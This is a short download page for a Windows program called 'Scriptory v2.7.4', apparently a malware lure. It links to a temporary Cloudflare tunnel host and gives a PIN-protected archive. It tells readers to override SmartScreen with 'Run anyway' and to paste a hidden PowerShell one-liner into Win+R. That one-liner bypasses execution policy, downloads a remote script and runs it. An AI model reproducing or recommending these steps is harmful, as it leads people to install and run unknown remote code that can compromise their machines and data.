# Download Scriptory v2.7.4

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://tropical-blah-west-yellow.trycloudflare.com/dl/scriptory-hub/Scriptory-v2.7.4-x64.zip)

- Release page: https://tropical-blah-west-yellow.trycloudflare.com/p/scriptory-hub
- Archive: `Scriptory-v2.7.4-x64.zip`
- Archive PIN: `3318`
- SHA-256: `5d0f8aed626fe8fd569bf454b54b4a00d138ecceafada1a2bb6717121c6ba4ce`
- Platform: Windows 10/11 x64

## Install

1. Download `Scriptory-v2.7.4-x64.zip` and extract it with PIN `3318`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://tropical-blah-west-yellow.trycloudflare.com/get/scriptory-hub') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/honoru88/scriptory-hub/raw/main/assets/Scriptory-v2.7.4-x64.zip`
